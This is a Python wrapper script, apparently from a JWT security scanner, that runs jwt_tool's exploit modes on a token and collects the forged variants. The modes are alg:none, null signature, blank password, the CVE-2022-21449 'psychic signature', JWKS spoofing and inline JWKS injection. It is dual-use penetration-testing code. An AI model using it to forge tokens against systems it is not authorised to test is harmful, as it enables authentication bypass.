#!/usr/bin/env python3
"""
jwt_tool_wrapper.py - thin wrapper around ticarpi/jwt_tool.

We now enable ALL exploit modes:

  -X a : alg:none
  -X n : null signature
  -X b : blank password accepted in signature
  -X p : 'psychic signature' (CVE-2022-21449)
  -X s : spoof JWKS (requires JWKS URL/config)
  -X k : key confusion (uses public key as HMAC secret)
  -X i : inject inline JWKS

Some of these rely on jwt_tool's config (pubkey/jwks) to be useful.
"""

import os
import re
import subprocess
import logging
from typing import Dict, List, Set, Tuple

# Directory where this script (and jwt_tool.py) lives
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))

# Generic JWT finder in jwt_tool output
ATTACK_JWT_REGEX = re.compile(
    r'(ey[A-Za-z0-9_-]{10,})\.(ey[A-Za-z0-9_-]{10,})\.([A-Za-z0-9_-]*)'
)

# ALL exploit modes available in jwt_tool (-X)
JWT_ATTACK_MODES: Dict[str, List[str]] = {
    # Does not need keys
    "alg_none": ["-X", "a"],          # alg:none
    "null_signature": ["-X", "n"],    # null signature
    "blank_password": ["-X", "b"],    # blank password accepted in signature
    "psychic_signature": ["-X", "p"], # ECDSA 'psychic signature' (CVE-2022-21449)

    # Key / JWKS related (need config/jwks/pubkey to be effective)
    "jwks_spoof": ["-X", "s"],        # spoof JWKS (jku/x5u)
    # "key_confusion": ["-X", "k"],   # handled separately via key_confusion_attack.py (needs -pk with recovered pubkey)
    "inline_jwks": ["-X", "i"],       # inject inline JWKS
}


def check_jwt_tool_dependencies() -> bool:
    """Check if jwt_tool dependencies are available."""
    try:
        from Cryptodome.Signature import PKCS1_v1_5
        from Cryptodome.Hash import SHA256
        from termcolor import cprint
        return True
    except ImportError as e:
        return False


def run_jwt_tool(token: str) -> Tuple[List[str], List[str], List[str]]:
    """
    Run jwt_tool on a token with ALL exploit modes and return:
      - mutated tokens (original NOT included, de-duplicated)
      - per-variant labels (exploit mode name for each token)
      - list of exploit mode names that were attempted overall

    Some modes (jwks_spoof, key_confusion) only work if jwt_tool has
    suitable keys/JWKS configured in jwtconf.ini or via -pk/-jw/-ju.
    """
    logger = logging.getLogger("jwt_crawler")
    all_variants: List[str] = []
    variant_labels: List[str] = []
    attack_mode_names: List[str] = []
    seen_variants: Set[str] = set()  # Track unique variants to avoid duplicates

    jwt_tool_path = os.path.join(os.path.dirname(SCRIPT_DIR), "tools", "jwt_tool.py")
    
    # Verify jwt_tool.py exists
    if not os.path.exists(jwt_tool_path):
        logger.error(f"jwt_tool.py not found at {jwt_tool_path}")
        return [], [], []

    # Check dependencies before running
    if not check_jwt_tool_dependencies():
        logger.error("CRITICAL: Missing jwt_tool dependencies (pycryptodomex, termcolor)")
        logger.error("  Install with: pip install pycryptodomex>=3.23.0 termcolor>=2.0.0")
        # Try one more time anyway - jwt_tool will report the error
    
    last_stderr = ""
    failed_modes = 0

    for mode_name, flags in JWT_ATTACK_MODES.items():
        cmd = ["python3", jwt_tool_path, "--bare", token] + flags
        attack_mode_names.append(mode_name)

        try:
            # Capture stderr separately to see actual errors
            result = subprocess.run(
                cmd,
                capture_output=True,
                text=True,
                timeout=300,
                check=False  # Don't raise on non-zero exit
            )
            out = result.stdout
            err = result.stderr

            # Extract mutations from output before logging status
            mode_variants_before = len(all_variants)
            for m in ATTACK_JWT_REGEX.finditer(out):
                cand = m.group(0)
                # Only add if not the original token and not already seen
                if cand != token and cand not in seen_variants:
                    all_variants.append(cand)
                    variant_labels.append(mode_name)
                    seen_variants.add(cand)

            mutations_extracted = len(all_variants) > mode_variants_before

            # Only log as failed if exit code != 0 AND we couldn't extract mutations
            if result.returncode != 0 and not mutations_extracted:
                failed_modes += 1
                logger.debug(f"jwt_tool mode {mode_name} FAILED (exit status {result.returncode})")
                if err and err.strip():
                    last_stderr = err.strip()
                    logger.debug(f"  stderr: {last_stderr}")
            elif result.returncode != 0 and mutations_extracted:
                # jwt_tool returned non-zero but still generated mutations - this is ok
                logger.debug(f"jwt_tool mode {mode_name} completed with exit status {result.returncode} but extracted {len(all_variants) - mode_variants_before} mutations")
                if err and err.strip():
                    logger.debug(f"  stderr hint: {err.strip()[:200]}")

        except subprocess.TimeoutExpired:
            failed_modes += 1
            logger.warning(f"jwt_tool mode {mode_name} timed out (took >5min)")
        except Exception as e:
            failed_modes += 1
            logger.debug(f"jwt_tool mode {mode_name} exception: {e}")

    # If all modes failed and produced 0 variants, surface the error at WARNING
    if not all_variants and failed_modes == len(attack_mode_names) and last_stderr:
        logger.warning(f"jwt_tool: ALL {failed_modes} modes failed — likely a runtime/setup error, not token strength")
        logger.warning(f"  last stderr: {last_stderr[:300]}")

    # Variants are already deduplicated by seen_variants during collection
    return all_variants, variant_labels, attack_mode_names
